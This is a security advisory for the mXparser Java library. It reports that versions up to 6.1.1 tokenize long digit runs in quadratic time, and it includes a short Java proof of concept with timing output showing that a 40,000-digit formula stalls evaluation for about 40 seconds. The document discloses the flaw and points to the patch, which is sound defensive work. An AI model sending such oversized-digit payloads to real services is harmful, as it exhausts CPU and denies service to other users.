---
title: Quadratic-time tokenization of long numeric literals stalls expression evaluation
summary: A formula that's just a 40,000-digit number takes mXparser about 40 seconds to read, and it can't be cancelled, so anyone who can type a formula can tie up a CPU.
ghsa: GHSA-7fcj-crmh-pvhp
repo: mariuszgromada/MathParser.org-mXparser
severity: medium
cwes: [CWE-407]
ecosystem: maven
packages:
  - { name: 'org.mariuszgromada.math:MathParser.org-mXparser', affected: '<= 6.1.1', patched: 6.1.2 }
fixes:
  - https://github.com/mariuszgromada/MathParser.org-mXparser/commit/cda28d1b4d32b5832ac8334a814cc85fdc221df0
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: mariuszgromada, role: coordinator }
  - { login: mariuszgromada, role: remediation_developer }
timeline:
  - { date: 2026-09-28, event: reported }
  - { date: 2026-09-30, event: triaged }
  - { date: 2026-10-25, event: patched }
  - { date: 2026-10-25, event: released, note: 6.1.2 }
  - { date: 2026-10-25, event: published }
links:
  - { label: 6.1.2 release notes, url: 'https://github.com/mariuszgromada/MathParser.org-mXparser/releases/tag/v.6.1.2' }
---

## Summary

`Expression.calculate()` and `Expression.checkSyntax()` take time quadratic in the length of a numeric literal in the expression string. The number tokenizer scans a run of digit characters and, at every position, takes a growing substring and matches it against a regular expression to record the longest valid number. It never stops once a match is found, so every prefix of the run is re-tested and each match is linear in the prefix length, giving O(L²) work for a digit run of length L. This happens in `tokenizeExpressionString` during `checkSyntax`, before any calculation, so `cancelCurrentCalculation()` cannot interrupt it. mXparser is widely used to evaluate expressions supplied by end users, so a single short string can pin the calling thread.

## Proof of concept

Installed `org.mariuszgromada.math:MathParser.org-mXparser` 6.1.1 from Maven Central.

```java
import org.mariuszgromada.math.mxparser.*;

public class Poc {
    public static void main(String[] args) {
        License.iConfirmNonCommercialUse("poc");
        for (int digits : new int[]{10000, 20000, 40000}) {
            StringBuilder number = new StringBuilder();
            for (int i = 0; i < digits; i++) number.append('9');
            long start = System.currentTimeMillis();
            new Expression(number.toString()).calculate();
            System.out.println(digits + " digits -> " + (System.currentTimeMillis() - start) + " ms");
        }
    }
}
```

Output:

```
10000 digits -> 3117 ms
20000 digits -> 10686 ms
40000 digits -> 43809 ms
```

Doubling the digit count roughly quadruples the time, which confirms quadratic scaling. `Double.parseDouble` on the same 40,000-digit string returns in about 3 ms, so the cost is in the tokenizer, not the JDK.

## Impact

Anyone who can submit an expression string - a calculator field, a formula column, a rule input - can make one evaluation burn tens of seconds of single-threaded CPU with a payload of about 40 KB, and larger inputs scale as the square. Repeated requests exhaust the thread pool and deny service to other users. It needs no special characters and no non-default options: a plain run of digits is enough.
